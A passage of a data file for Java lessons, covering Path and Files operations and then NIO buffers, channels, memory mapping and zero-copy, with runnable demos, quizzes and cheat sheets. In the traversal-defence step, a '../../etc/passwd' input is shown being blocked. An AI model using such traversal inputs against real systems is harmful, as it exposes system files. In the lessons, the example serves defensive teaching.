      c: ['warn', 'Compare with Path.startsWith, not String.startsWith: “/data/app-secret” starts with the string “/data/app”.'], bad: ['path'], on: ['files'], o: { mem: { c: ['base = /data/app   name = ../../etc/passwd', 'base.resolve(name).normalize() → /etc/passwd', 'startsWith(base) → false → 400 Bad Request'], hl: [1, 2] } }, note: 'Path p = base.resolve(name).normalize(); if (!p.startsWith(base)) throw new SecurityException(name);', m: ['no', '-', 'no'], hub: [['fast', 'file-uploads']] },
    { tag: 'CONCEPT', n: 'Recursive delete', h: 'Deleting and copying a tree: order is everything',
      p: ['`Files.delete` refuses a directory that has content and throws `DirectoryNotEmptyException`; the JDK deliberately has no one-call recursive delete. Since `walk` lists parents before children, **reverse order** gives children first: `walk.sorted(Comparator.reverseOrder())` and then delete each path. Sorting collects the list first, so the walk is finished before anything disappears.',
        'For a large tree, `walkFileTree` deletes files in `visitFile` and directories in `postVisitDirectory` without collecting everything. Copying a tree goes the other way, in natural order: create each directory, then copy its files to `target.resolve(source.relativize(p))`. Before deleting anything recursively, check the root path carefully: a wrongly resolved or empty variable is how programs erase the wrong folder.'],
      c: ['tip', 'Delete in reverse order (children first), copy in natural order (parents first).'], on: ['files', 'fs'], o: { mem: { c: ['walk:    root → reports → reports/2026 → jan.csv', 'reverse: jan.csv → reports/2026 → reports → root', 'copy to: target.resolve(source.relativize(p))'], hl: [1] } }, note: 'for (Path f : walk.sorted(Comparator.reverseOrder()).toList()) Files.delete(f);', m: ['yes', 'path list', 'YES'] },
    { tag: 'TRADE-OFF', n: 'File systems', h: 'The same API works on zip files and in memory',
      p: ['`Path` belongs to a `FileSystem`, and the default one is only one provider. `FileSystems.newFileSystem(zipPath)` opens a **zip or jar** as a file system, so `Files.copy`, `walk` and `readString` work inside the archive. Libraries such as Jimfs provide an in-memory file system, which makes file-heavy code testable without touching the disk. Paths from different providers cannot be mixed in `resolve`.',
        'This is why methods should accept a `Path` parameter instead of a `String` or `File`: `path.toFile()` throws `UnsupportedOperationException` for anything but the default provider. Object stores such as S3 are **not** file systems, though: they have no real directories and no atomic rename of a folder, and every call is an HTTP request. Put a small storage interface of your own in front of them.'],
      c: ['tip', 'Take `Path` parameters in your APIs; tests can then pass a temporary directory or an in-memory file system.'], on: ['fs', 'path'], o: { mem: { c: ['default   /data/app/a.txt', 'zip       archive.zip → /docs/readme.txt', 'in-memory (Jimfs) for tests'], hl: [1] } }, note: 'try (FileSystem zip = FileSystems.newFileSystem(Path.of("a.zip"))) { Files.readString(zip.getPath("/docs/readme.txt")); }', m: ['depends', '-', 'YES'] },
    { tag: 'INTERVIEW', n: 'Typical asks', h: 'What interviewers ask about files',
      p: ['“**How do you process a 10 GB file with 1 GB of heap?**” Stream it with `Files.lines` or a `BufferedReader` and aggregate as you go; never call `readAllLines`. “**How do you update a config file safely?**” Temp file in the same directory, write, close, atomic move. “**What is the difference between `File` and `Path`?**” Name versus operations, exceptions versus booleans, symbolic links and attributes, pluggable file systems.',
        '“**Why did your job run out of file handles?**” Unclosed `Files.lines`, `list` or `walk` streams, since most streams in Java need no closing and people forget that these do. “**Is `Files.exists` safe?**” Only as information, not as a guard for the next operation. Mentioning the race, and the exception-based alternative, separates a careful answer from a memorised one.'],
      c: ['key', 'Say “lazy stream, close it, aggregate early” and “temp file plus atomic move”: that covers most file questions.'], on: ['path', 'files', 'fs', 'attr'], o: { mem: { c: ['10 GB, 1 GB heap → Files.lines + count / sum', 'safe update → tmp + ATOMIC_MOVE', 'too many open files → unclosed lines / list / walk'], hl: [0, 1, 2] } }, note: 'Streams over collections need no close(); streams over files do.', m: ['yes', 'constant', 'YES'] },
    { tag: 'RECAP', n: 'Rule table', h: '`Path` and `Files` in one table',
      p: ['A `Path` is an immutable name whose arithmetic never touches the disk; `Files` performs the operations and throws exceptions that say what went wrong. Use the one-liners for small files and lazy, closed streams for large ones. Write through a temporary file and an atomic move, and act first instead of checking first.',
        'For paths that contain user input, resolve, normalise and verify with `Path.startsWith`. Delete trees in reverse order. Accept `Path` in your own methods so that tests can use temporary directories. Next lesson: one level deeper, buffers and channels, where you control positions in the file, share memory with the operating system and avoid copies.'],
      c: ['key', 'Name with Path, act with Files, close lazy streams, publish with an atomic move.'], on: ['path', 'files', 'fs', 'attr'], o: { mem: { hl: [0, 1, 2, 3] } }, note: 'resolve · relativize · normalize   |   readString · lines · walk · find   |   ATOMIC_MOVE · CREATE_NEW', m: ['-', '-', 'lines/walk'],
      table: [['Task', 'Call', 'Remember'], ['Small text file', 'Files.readString / writeString', 'UTF-8; write truncates'], ['Huge text file', 'Files.lines', 'lazy; close it'], ['Append', 'CREATE, APPEND', 'APPEND alone needs the file'], ['Create only if absent', 'CREATE_NEW', 'atomic'], ['Safe replace', 'temp file + ATOMIC_MOVE', 'same directory'], ['Search a tree', 'Files.find / walk', 'close; unspecified order'], ['Delete a tree', 'walk + reverseOrder', 'children first'], ['User-supplied name', 'resolve + normalize + startsWith', 'Path, not String'], ['Size, type and times', 'readAttributes', 'one system call']] },
  ],
  code: { title: 'JAVA', name: 'Main.java', local: 'works on a real temporary directory; run it on your own JDK', src: `import java.io.IOException;
import java.nio.file.*;
import java.nio.file.attribute.*;
import java.util.*;
import java.util.stream.*;

public class Main {
    static String unix(Path p) { return p.toString().replace('\\\\', '/'); }   // same output on Windows and Linux

    public static void main(String[] args) throws IOException {
        // Path is only a name: none of this touches the disk
        Path p = Path.of("shop", "orders", "..", "reports", "jan.csv");
        System.out.println(unix(p) + " -> " + unix(p.normalize()));
        System.out.println(p.getFileName() + " " + p.getNameCount() + " " + unix(p.getParent()));
        Path base = Path.of("shop");
        System.out.println(unix(base.resolve("reports/feb.csv")) + " | " + unix(base.relativize(Path.of("shop/reports/feb.csv")))
            + " | " + unix(Path.of("shop/a.txt").resolveSibling("b.txt")));

        Path root = Files.createTempDirectory("files-demo");
        try {
            // create, write, read
            Path reports = Files.createDirectories(root.resolve("reports/2026"));
            Path jan = reports.resolve("jan.csv");
            Files.writeString(jan, "id,qty\\nA1,3\\n");
            Files.writeString(jan, "B2,5\\n", StandardOpenOption.APPEND);
            System.out.println(Files.readAllLines(jan) + " " + Files.size(jan) + " bytes");
            Files.write(root.resolve("readme.txt"), List.of("hello", "files"));

            // copy, move, exists
            Path copy = Files.copy(jan, reports.resolve("feb.csv"));
            try {
                Files.copy(jan, copy);
            } catch (FileAlreadyExistsException e) {
                System.out.println("FileAlreadyExistsException");
            }
            Files.copy(jan, copy, StandardCopyOption.REPLACE_EXISTING);
            Files.move(copy, reports.resolve("mar.csv"), StandardCopyOption.ATOMIC_MOVE);
            System.out.println(Files.exists(copy) + " " + Files.exists(reports.resolve("mar.csv")) + " mismatch " + Files.mismatch(jan, reports.resolve("mar.csv")));

            // lazy streams hold an open directory or file: close them
            try (Stream<String> lines = Files.lines(jan)) {
                System.out.println(lines.skip(1).mapToInt(l -> Integer.parseInt(l.split(",")[1])).sum());
            }
            try (Stream<Path> walk = Files.walk(root)) {
                System.out.println(walk.filter(Files::isRegularFile).map(f -> unix(root.relativize(f))).sorted().toList());
            }
            try (Stream<Path> found = Files.find(root, 5, (f, a) -> a.isRegularFile() && a.size() > 15)) {
                System.out.println(found.map(f -> f.getFileName().toString()).sorted().toList());
            }

            BasicFileAttributes a = Files.readAttributes(jan, BasicFileAttributes.class);
            System.out.println(a.isRegularFile() + " " + a.isDirectory() + " " + a.size());
            try {
                Files.delete(reports);
            } catch (DirectoryNotEmptyException e) {
                System.out.println("DirectoryNotEmptyException");
            }
            try {
                Files.readString(root.resolve("missing.txt"));
            } catch (NoSuchFileException e) {
                System.out.println("NoSuchFileException " + Path.of(e.getFile()).getFileName());
            }
        } finally {
            try (Stream<Path> walk = Files.walk(root)) {             // children before parents
                for (Path f : walk.sorted(Comparator.reverseOrder()).toList()) Files.delete(f);
            }
        }
        System.out.println("cleaned up " + !Files.exists(root));
    }
}`, out: `shop/orders/../reports/jan.csv -> shop/reports/jan.csv
jan.csv 5 shop/orders/../reports
shop/reports/feb.csv | reports/feb.csv | shop/b.txt
[id,qty, A1,3, B2,5] 17 bytes
FileAlreadyExistsException
false true mismatch -1
8
[readme.txt, reports/2026/jan.csv, reports/2026/mar.csv]
[jan.csv, mar.csv]
true false 17
DirectoryNotEmptyException
NoSuchFileException missing.txt
cleaned up true` },
  quiz: [
    ['What does `Path.of("/data").resolve("/etc/passwd")` return?', ['/data/etc/passwd', '/etc/passwd', 'It throws InvalidPathException'], 1, 'An absolute argument replaces the base path.'],
    ['Which of these must be closed?', ['Files.readAllLines', 'Files.lines', 'list.stream()'], 1, 'Files.lines, list, walk and find keep a file or directory open.'],
    ['How do you replace a file so readers never see a partial version?', ['Truncate and write it', 'Write a temp file in the same directory, then move it with ATOMIC_MOVE', 'Delete it, then write the new one'], 1, 'A rename within a file system is atomic.'],
  ],
  cheat: ['Path.of(a, b) · resolve · resolveSibling · relativize · normalize (text only) · toRealPath (disk, links).', 'readString/writeString (11), readAllLines, write; UTF-8 default; default write = CREATE + TRUNCATE_EXISTING.', 'APPEND, CREATE_NEW (atomic), REPLACE_EXISTING, ATOMIC_MOVE.', 'Files.lines/list/walk/find: lazy, try-with-resources, errors as UncheckedIOException.', 'Delete a tree: walk → reverseOrder → delete; or walkFileTree.', 'Traversal defence: base.resolve(name).normalize().startsWith(base) on Path objects.', 'exists() then act = race; act and catch NoSuchFileException.', 'readAttributes = one call; Files.mismatch (12) = -1 when equal.'],
}),
'nio-channels-buffers': lesson({
  min: 24,
  learn: ['Read a buffer’s state (position, limit, capacity) and use `flip`, `clear`, `compact` and `rewind` correctly', 'Use `FileChannel` for sequential, positional and scatter/gather I/O, with correct read and write loops', 'Explain heap versus direct buffers and where direct memory is accounted', 'Map a file into memory and describe page cache, `force` and when unmapping happens', 'Explain zero-copy with `transferTo` and why Kafka is fast because of it', 'Choose between streams, channels and mapping for a given job'],
  met: ['Position', 'Limit', 'Capacity'],
  boxes: [['ch', 'Channel', 'route', 'FileChannel · SocketChannel'], ['heap', 'Heap buffer', 'layers', 'byte[] · moved by the GC'], ['direct', 'Direct buffer', 'chip', 'native memory, fixed address'], ['page', 'Page cache', 'db', 'the OS keeps file pages in RAM']],
  extra: { mem: { k: 'chips', x: 500, y: 320, w: 860, l: 'BYTEBUFFER · CAPACITY 8', c: ['J', 'a', 'v', 'a', '·', '·', '·', '·'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: 'Channels move blocks, buffers hold them',
      p: ['Streams deliver bytes one direction at a time, and you get an array filled for you. **NIO** (Java 1.4, package `java.nio`) works in blocks: a **channel** is an open connection to a file or socket, and a **buffer** is a container that a channel fills or empties. A `FileChannel` can read and write, jump to any position, lock regions, map the file into memory, and copy to another channel inside the kernel.',
        'You will seldom write this code in a business application, yet it is underneath the tools you use: Netty, Kafka, Lucene, database drivers and the JDK’s own `Files.copy`. Interviewers ask about `flip()`, direct memory and zero-copy because the answers show whether you understand what happens between your program and the disk. This lesson builds that picture step by step.'],
      c: ['key', 'A stream gives you bytes; a channel exchanges whole buffers with the operating system.'], on: ['ch', 'heap'], f: [['ch', 'heap', 'good', 'read(buf)']], o: { mem: { hl: [0, 1, 2, 3] } }, note: 'FileChannel ch = FileChannel.open(path, READ);   int n = ch.read(buffer);', m: ['0', '8', '8'], v: 'Java 1.4' },
    { tag: 'THEORY', n: 'Three numbers', h: 'A buffer is an array plus position, limit and capacity',
      p: ['`ByteBuffer.allocate(8)` creates eight zero bytes and three numbers. **Capacity** is the fixed size. **Position** is the index of the next `get` or `put`, and moves forward by itself. **Limit** is the first index you may not touch. While writing, the limit equals the capacity; while reading, it marks the end of the data. Always `0 ≤ position ≤ limit ≤ capacity`.',
        'Reading past the limit throws `BufferUnderflowException`, writing past it `BufferOverflowException`. `remaining()` is `limit − position` and `hasRemaining()` drives most loops. **Absolute** methods such as `get(3)` or `putInt(0, 258)` take an index and leave the position alone. There are buffers for other primitives (`CharBuffer`, `IntBuffer`…), but channels speak `ByteBuffer`.'],
      c: ['key', 'Position moves, limit stops, capacity never changes.'], on: ['heap'], o: { mem: { c: ['J', 'a', 'v', 'a', '·', '·', '·', '·'], hl: [0, 1, 2, 3] } }, note: 'put 4: position=4 limit=8 capacity=8', m: ['4', '8', '8'] },
    { tag: 'CONCEPT', n: 'flip()', h: '`flip()` switches the buffer from writing to reading',
      p: ['After four `put` calls the position is 4. Reading now would return bytes 4 to 7, which are empty. `flip()` sets **limit = position** and **position = 0**, so the readable window is exactly the data you wrote. That is all it does: no bytes are copied. Forgetting it is the most famous NIO bug, and it usually shows up as zeros in a file or a write of the unused rest of the buffer.',
        'Calling `flip()` **twice** is just as wrong: the second call sets the limit to 0, and nothing is left to read. The rhythm to remember is **fill, flip, drain, clear**. Fill means a channel `read(buf)` or `put`; drain means a channel `write(buf)` or `get`. The names are from the channel’s point of view: `channel.read(buf)` writes **into** the buffer.'],
      c: ['warn', 'No flip: you read garbage after your data. Two flips: you read nothing.'], on: ['heap'], o: { mem: { c: ['J', 'a', 'v', 'a', '| limit', '·', '·', '·'], hl: [0] } }, note: 'fill → flip() → drain → clear()   ·   flip: position=0 limit=4 capacity=8', m: ['0', '4', '8'] },
    { tag: 'CONCEPT', n: 'clear & compact', h: '`clear`, `compact`, `rewind`: three ways to start over',
      p: ['`clear()` sets position to 0 and limit to capacity, ready for filling. Despite its name it **erases nothing**; the old bytes are still there until overwritten, as the demo shows. Use it when everything was consumed. `rewind()` sets only the position to 0, to read the same data again, for example to send one message to several channels.',
        '`compact()` is for a **partly drained** buffer. It copies the unread bytes to the front, sets the position behind them and the limit to capacity, so the next read appends. You need it when messages are cut at arbitrary places: a network read may end in the middle of a message, and those bytes must survive until the rest arrives. Using `clear()` there silently loses data.'],
      c: ['key', 'Everything consumed: clear(). Something left over: compact().'], on: ['heap'], o: { mem: { c: ['v', 'a', '← next put', '·', '·', '·', '·', '·'], hl: [0, 1] } }, note: 'after reading "Ja": compact → position=2 limit=8; put(\'!\'), flip → "va!"', m: ['2', '8', '8'] },
    { tag: 'CONCEPT', n: 'FileChannel loops', h: 'Reading and writing files with correct loops',
      p: ['`ch.read(buf)` returns the number of bytes placed in the buffer, or **-1** at the end of the file. `ch.write(buf)` may write fewer bytes than remain, particularly on sockets, so the safe form is `while (buf.hasRemaining()) ch.write(buf);`. A complete copy loop is: read, flip, write until empty, clear, repeat. Allocate the buffer **once** outside the loop, not per iteration.',
        'A subtle trap: if the buffer has no space left, `read` returns **0**, not -1. A loop that forgets `clear()` therefore runs forever without an error. `FileChannel.open(path, READ, WRITE, CREATE)` takes the same options as `Files`, and channels are closed with try-with-resources. Existing streams offer one as well, through `fileInputStream.getChannel()`.'],
      c: ['warn', 'read() returning 0 forever means a full buffer: clear() or compact() is missing.'], on: ['ch', 'heap'], f: [['ch', 'heap', 'good', 'read / write']], o: { mem: { c: ['while (in.read(buf) != -1) {', '    buf.flip();', '    while (buf.hasRemaining()) out.write(buf);', '    buf.clear(); }'], hl: [1, 2, 3] } }, note: 'ByteBuffer buf = ByteBuffer.allocate(64 * 1024);   // once, then reuse', m: ['0', 'n', '64 KB'] },
    { tag: 'CONCEPT', n: 'Random access', h: 'Positional reads: jump to record 2 without reading record 1',
      p: ['With fixed-size records, record *n* starts at `n * size`. `ch.read(buf, position)` and `ch.write(buf, position)` access that place directly and **do not change** the channel’s own position. The demo updates four bytes in the middle of a file, and the rest is untouched. This is how databases address **pages**: a page number times the page size gives the offset.',
        'Positional calls have a second advantage: several threads can read different parts of one `FileChannel` at the same time without a lock, since they share no position (on Windows the JDK serialises these calls internally). **Scatter/gather** passes an array of buffers in one call, so a header and a body can be read into separate buffers, or written as one unit without joining them first.'],
      c: ['key', 'offset = record number × record size: fixed-size records give you random access for free.'], on: ['ch', 'page'], o: { mem: { c: ['[1 | 100]', '[2 | 175] ← offset 8', '[3 | 300]'], hl: [1] } }, note: 'ch.write(ByteBuffer.allocate(4).putInt(0, 175), 8 + 4);   → record 2: 2 175', m: ['8', '16', '24'], hub: [['sys', 'b-trees']] },
    { tag: 'THEORY', n: 'Direct buffers', h: 'Heap or direct: where the bytes live and what it costs',
      p: ['`ByteBuffer.allocate` wraps a `byte[]` on the heap. The garbage collector may move it, so the OS cannot be given its address: for I/O the JDK first copies into a temporary **direct** buffer. `allocateDirect` reserves memory **outside the heap** at a fixed address, so the kernel can use it immediately and that copy disappears. Allocation is slow, though, which is why direct buffers are reused or pooled, as Netty does.',
        'Direct memory is not part of `-Xmx`. Its limit is `-XX:MaxDirectMemorySize`, which by default equals the maximum heap size, and exceeding it gives `OutOfMemoryError: Cannot reserve … bytes of direct buffer memory`. The memory is freed only once the small buffer object on the heap is collected. In a container, heap plus direct memory plus Metaspace plus thread stacks must fit, or the process is killed.'],
      c: ['warn', 'A container killed for memory while the heap looks healthy: check direct buffers.'], on: ['direct', 'ch'], dim: ['heap'], o: { mem: { c: ['allocate:       byte[] on the heap → copy → kernel', 'allocateDirect: native memory → kernel', 'limit: -XX:MaxDirectMemorySize (default = max heap)'], hl: [1, 2] } }, note: 'ByteBuffer.allocateDirect(1 << 20)   // once, at startup, then reuse', m: ['0', '1 MB', '1 MB'] },
    { tag: 'CONCEPT', n: 'Byte order', h: 'Endianness, slices and read-only views',
      p: ['`putInt(258)` writes `0 0 1 2`: the most significant byte first, called **big-endian**, which is Java’s default and the order used by network protocols. x86 and ARM processors and many file formats (BMP, WAV, ZIP) are little-endian. Reading with the wrong order gives plausible but wrong numbers: 258 becomes 33,619,968. Set it with `buf.order(ByteOrder.LITTLE_ENDIAN)`.',
        '`slice()`, `duplicate()` and `asReadOnlyBuffer()` create **views**: new position and limit, same memory. Changing a slice changes the original, which is the point, since parsers can hand out parts of a packet without copying. A classic trap is that every view starts again as **big-endian** whatever the original was set to. `wrap(array)` is a view too, over your array.'],
      c: ['tip', 'New views reset to big-endian: call order(…) again after slice() or duplicate().'], on: ['heap', 'direct'], o: { mem: { c: ['258 big-endian    → 00 00 01 02', 'same bytes, little-endian → 33,619,968', 'slice.put(0, 99) → backing[1] is 99'], hl: [1, 2] } }, note: 'buf.slice().order(buf.order())', m: ['0', '4', '4'] },
    { tag: 'THEORY', n: 'Memory mapping', h: 'Memory-mapped files: the file becomes an array',
      p: ['`ch.map(READ_WRITE, 0, size)` makes file content appear as memory. Nothing is read at that moment; touching an address causes a **page fault**, and the OS loads that page (typically 4 KB) into its **page cache**. Further access is an ordinary memory read with no system call, and several processes that map the same file share one copy. Lucene and many databases read their indexes this way.',
        'Writes change memory first; the OS saves the pages later, and `force()` does so now. Two limits matter: a `MappedByteBuffer` covers at most 2 GB, because its index is an `int`, and it is unmapped only when the **GC** collects it, which on Windows prevents deleting the file. Since Java 22, `ch.map(mode, offset, size, arena)` returns a `MemorySegment` with a `long` size that is unmapped when the arena closes.'],
      c: ['key', 'Mapping suits large files with random reads. Unmapping is up to the GC unless you use an Arena (22+).'], on: ['page', 'direct'], f: [['page', 'direct', 'good', 'mapped']], o: { mem: { c: ['address touched → page fault → OS loads 4 KB', 'touched again → plain memory read', 'force() → changed pages to disk'], hl: [0, 1] } }, note: 'MemorySegment map = ch.map(FileChannel.MapMode.READ_WRITE, 0, size, arena);', m: ['-', '≤ 2 GB', 'file size'], v: 'Java 22: Arena mapping' },
    { tag: 'CASE', n: 'Zero-copy', h: 'Why Kafka sends gigabytes with little CPU: `transferTo`',
      p: ['Sending a file over a socket with a normal loop copies the data four times: disk to page cache, page cache to your buffer, your buffer to the socket buffer, socket buffer to the network card, plus two switches into the kernel per round. Yet the program never looks at the bytes. `fileChannel.transferTo(position, count, socketChannel)` asks the kernel to do it alone (`sendfile` on Linux).',
        'The data goes from the page cache to the network card without entering the JVM. Kafka stores messages on disk in exactly the format it sends, so serving consumers is mostly `transferTo`. The limit is that nothing may change on the way: with **TLS** the bytes must be encrypted in the process, and the benefit is gone. The call may transfer less than requested, so it belongs in a loop.'],
      c: ['key', 'Zero-copy works when the bytes on disk are exactly the bytes on the wire. TLS breaks that.'], on: ['ch', 'page'], dim: ['heap', 'direct'], o: { mem: { c: ['loop:       disk → page cache → JVM buffer → socket buffer → NIC', 'transferTo: disk → page cache → NIC', 'with TLS:   back to the loop'], hl: [1] } }, note: 'while (pos < size) pos += in.transferTo(pos, size - pos, out);', m: ['pos', 'size', '-'], hub: [['kafka', 'tls-listeners']] },
    { tag: 'PROBLEM', n: 'Durability', h: 'What “written” means: page cache, `force`, file locks',
      p: ['When `write` returns, the data is in the **page cache**, safe from a crash of your program but not from a power failure. `ch.force(false)` writes the content to the device, `force(true)` the metadata as well. It takes from a fraction of a millisecond to several milliseconds, so databases group several commits into one call. This is the idea behind a **write-ahead log**: append, force, then confirm.',
        '`ch.lock()` takes a **file lock** against other processes. It is held for the whole JVM, so it does not coordinate threads: a second thread gets `OverlappingFileLockException`. On Linux it is **advisory**, meaning that programs which do not ask are not stopped. Avoid relying on locks on network file systems. For mutual exclusion between machines, use a database or a coordination service.'],
      c: ['warn', 'File locks protect against other processes that also lock; they do not coordinate threads in one JVM.'], bad: ['page'], on: ['ch'], o: { mem: { c: ['write()      → page cache (process crash: safe, power loss: lost)', 'force(false) → disk', 'WAL: append → force → acknowledge'], hl: [1, 2] } }, note: 'try (FileLock lock = ch.tryLock()) { if (lock == null) return;  // another process is running }', m: ['-', '-', '-'], hub: [['sys', 'acid']] },
    { tag: 'TRADE-OFF', n: 'Which one?', h: 'Streams, channels or mapping?',
      p: ['For sequential reading of text, `BufferedReader` is simplest and fast enough; switching to channels gains little, since the disk or your parsing is the limit. Choose `FileChannel` for random access, in-place updates, positional reads from many threads, `force`, locks and `transferTo`. Choose mapping for large, read-mostly files that are read repeatedly at random places.',
        'Mapping has a price: page faults block at unpredictable moments, I/O errors surface as an `InternalError` instead of an `IOException`, and mapped pages count towards the container’s memory. With virtual threads a page fault also blocks the carrier. For sockets, channels with a `Selector` allow thousands of connections on one thread; the networking module shows that, and why most code can use virtual threads instead.'],
      c: ['tip', 'Start with Files and streams; move to channels for position, force, lock or transferTo; map last, after measuring.'], on: ['ch', 'heap', 'direct', 'page'], o: { mem: { c: ['sequential text → BufferedReader', 'random access, WAL, copy → FileChannel', 'huge read-mostly index → mapping'], hl: [0, 1, 2] } }, note: 'Files.copy(a, b)   // already uses the fastest way the OS offers', m: ['-', '-', '-'] },
    { tag: 'RECAP', n: 'Rule table', h: 'Buffers and channels in one table',
      p: ['A buffer is memory with position, limit and capacity; fill, flip, drain, then clear or compact. Channels exchange buffers with the operating system, may transfer less than asked, and can work at any position. Direct buffers save a copy but live outside the heap. Mapped files turn file access into memory access, with the OS page cache doing the work.',
        'For interviews: explain `flip()` with the three numbers, say where direct memory is limited, describe zero-copy and why TLS defeats it, and separate “written” from “durable”. Next lesson: back to everyday tasks, with archives, temporary files, watching a directory, and cleaning up reliably when things go wrong.'],
      c: ['key', 'fill → flip → drain → clear/compact; loop on partial writes; force() for durability.'], on: ['ch', 'heap', 'direct', 'page'], o: { mem: { c: ['fill', 'flip', 'drain', 'clear / compact'], hl: [0, 1, 2, 3] } }, note: 'read(buf) · flip() · while (hasRemaining()) write(buf) · clear()', m: ['0', 'limit', 'cap'],
      table: [['Call', 'Effect', 'Use'], ['flip()', 'limit = pos, pos = 0', 'after filling'], ['clear()', 'pos = 0, limit = cap', 'all consumed; erases nothing'], ['compact()', 'unread bytes to the front', 'partly consumed'], ['rewind()', 'pos = 0', 'read again'], ['read(buf, pos)', 'positional', 'random access, many threads'], ['allocateDirect(n)', 'native memory', 'long-lived, reused I/O buffers'], ['map(…)', 'file as memory', 'large, random, read-mostly'], ['transferTo(…)', 'kernel copy', 'file to socket or file'], ['force(true)', 'flush to the device', 'commit points']] },
  ],
  code: { title: 'JAVA', name: 'Buffers.java', src: `import java.nio.*;
import java.nio.charset.StandardCharsets;

public class Main {
    static void show(String step, ByteBuffer b) {
        System.out.println(step + ": position=" + b.position() + " limit=" + b.limit() + " capacity=" + b.capacity());
    }

    public static void main(String[] args) {
        ByteBuffer buf = ByteBuffer.allocate(8);
        show("allocate", buf);
        buf.put((byte) 'J').put((byte) 'a').put((byte) 'v').put((byte) 'a');
        show("put 4", buf);
        buf.flip();                                       // stop writing, start reading
        show("flip", buf);
        System.out.println((char) buf.get() + "" + (char) buf.get() + " remaining " + buf.remaining());
        buf.compact();                                    // keep the 2 unread bytes, go on writing
        show("compact", buf);
        buf.put((byte) '!').flip();
        System.out.println(StandardCharsets.US_ASCII.decode(buf));
        buf.rewind();
        show("rewind", buf);
        buf.clear();                                      // resets the marks, does not erase
        show("clear", buf);
        System.out.println("old byte still there: " + (char) buf.get(0));

        try {
            buf.putLong(1L).putInt(1);
        } catch (BufferOverflowException e) {
            System.out.println("BufferOverflowException");
        }

        // byte order and views
        ByteBuffer n = ByteBuffer.allocate(4).putInt(0, 258);
        System.out.println(n.get(2) + " " + n.get(3) + " little-endian " + n.order(ByteOrder.LITTLE_ENDIAN).getInt(0));
        byte[] backing = {1, 2, 3, 4};
        ByteBuffer wrapped = ByteBuffer.wrap(backing);
        ByteBuffer slice = wrapped.slice(1, 2);
        slice.put(0, (byte) 99);
        System.out.println(backing[1] + " direct=" + ByteBuffer.allocateDirect(4).isDirect() + " hasArray=" + wrapped.hasArray());
        try {
            wrapped.asReadOnlyBuffer().put((byte) 0);
        } catch (ReadOnlyBufferException e) {
            System.out.println("ReadOnlyBufferException");
        }
    }
}`, out: `allocate: position=0 limit=8 capacity=8
put 4: position=4 limit=8 capacity=8
flip: position=0 limit=4 capacity=8
Ja remaining 2
compact: position=2 limit=8 capacity=8
va!
rewind: position=0 limit=3 capacity=8
clear: position=0 limit=8 capacity=8
old byte still there: v
BufferOverflowException
1 2 little-endian 33619968
99 direct=true hasArray=true
ReadOnlyBufferException` },
  codes: [
    { title: 'JAVA', name: 'Channels.java', local: 'needs real files and FileChannel', note: 'Fixed-size records: write, update in place, copy inside the kernel, scatter into two buffers.', src: `import java.io.IOException;
import java.nio.ByteBuffer;
import java.nio.channels.FileChannel;
import java.nio.file.*;
import static java.nio.file.StandardOpenOption.*;

public class Main {
    static final int RECORD = 8;                          // fixed-size records: int id, int stock

    public static void main(String[] args) throws IOException {
        Path file = Files.createTempFile("stock", ".dat");
        Path copy = Files.createTempFile("stock", ".copy");
        try {
            try (FileChannel ch = FileChannel.open(file, WRITE)) {
                ByteBuffer buf = ByteBuffer.allocate(3 * RECORD);
                for (int id = 1; id <= 3; id++) buf.putInt(id).putInt(id * 100);
                buf.flip();
                while (buf.hasRemaining()) ch.write(buf);             // write() may be partial
                System.out.println("size " + ch.size());
            }

            // random access: update record 2 in place, read it back
            try (FileChannel ch = FileChannel.open(file, READ, WRITE)) {
                ch.write(ByteBuffer.allocate(4).putInt(0, 175), RECORD + 4);
                ByteBuffer rec = ByteBuffer.allocate(RECORD);
                ch.read(rec, RECORD);
                rec.flip();
                System.out.println("record 2: " + rec.getInt() + " " + rec.getInt());
            }

            // the kernel copies the bytes without a Java buffer in between
            try (FileChannel in = FileChannel.open(file, READ); FileChannel out = FileChannel.open(copy, WRITE)) {
                long pos = 0, size = in.size();
                while (pos < size) pos += in.transferTo(pos, size - pos, out);
                System.out.println("copied " + pos + ", mismatch " + Files.mismatch(file, copy));
            }

            // scatter: one read fills several buffers in order
            try (FileChannel ch = FileChannel.open(file, READ)) {
                ByteBuffer id = ByteBuffer.allocate(4), stock = ByteBuffer.allocate(4);
                ch.read(new ByteBuffer[] {id, stock});
                System.out.println("scatter: " + id.flip().getInt() + " " + stock.flip().getInt());
                System.out.println("end of file: " + ch.position(ch.size()).read(ByteBuffer.allocate(4)));
            }
        } finally {
            Files.deleteIfExists(file);
            Files.deleteIfExists(copy);
        }
    }
}`, out: `size 24
record 2: 2 175
copied 24, mismatch -1
scatter: 1 100
end of file: -1` },
    { title: 'JAVA', name: 'Mapped.java', jdk: 22, noviz: true, note: 'A memory-mapped file owned by an arena (Java 22): unmapped at close, so the file can be deleted at once.', src: `import java.io.IOException;
import java.lang.foreign.*;
import java.nio.channels.FileChannel;
import java.nio.file.*;
import static java.nio.file.StandardOpenOption.*;

public class Main {
    public static void main(String[] args) throws IOException {
        Path file = Files.createTempFile("counters", ".bin");
        try (FileChannel ch = FileChannel.open(file, READ, WRITE); Arena arena = Arena.ofConfined()) {
            // the file becomes memory: the OS loads and writes back pages on demand
            MemorySegment map = ch.map(FileChannel.MapMode.READ_WRITE, 0, 1024 * Long.BYTES, arena);
            for (int i = 0; i < 1024; i++) map.setAtIndex(ValueLayout.JAVA_LONG, i, i * 10L);
            map.setAtIndex(ValueLayout.JAVA_LONG, 500, -1L);         // an update is just a memory write
            map.force();                                             // flush changed pages to disk
            System.out.println("file size " + ch.size() + ", counter 1023 = " + map.getAtIndex(ValueLayout.JAVA_LONG, 1023));
        }                                                            // arena closed: unmapped right now
        byte[] bytes = Files.readAllBytes(file);
        System.out.println("counter 500 on disk: " + bytes[500 * 8] + " " + bytes[500 * 8 + 7]);
        Files.delete(file);                                          // works on Windows too, because it is unmapped
        System.out.println("deleted " + Files.notExists(file));
    }
}`, out: `file size 8192, counter 1023 = 10230
counter 500 on disk: -1 -1
deleted true` },
  ],
  quiz: [
    ['What does `flip()` do?', ['Reverses the bytes', 'limit = position, position = 0', 'Erases the buffer'], 1, 'It turns the written region into the readable region.'],
    ['Where is the memory of a direct buffer limited?', ['By -Xmx', 'By -XX:MaxDirectMemorySize', 'By -Xss'], 1, 'It lives outside the heap; the default limit equals the maximum heap size.'],
    ['When can `transferTo` not avoid copying through the JVM?', ['For files over 1 MB', 'When the data must be encrypted with TLS in the process', 'On Linux'], 1, 'Zero-copy needs the bytes to leave unchanged.'],
  ],
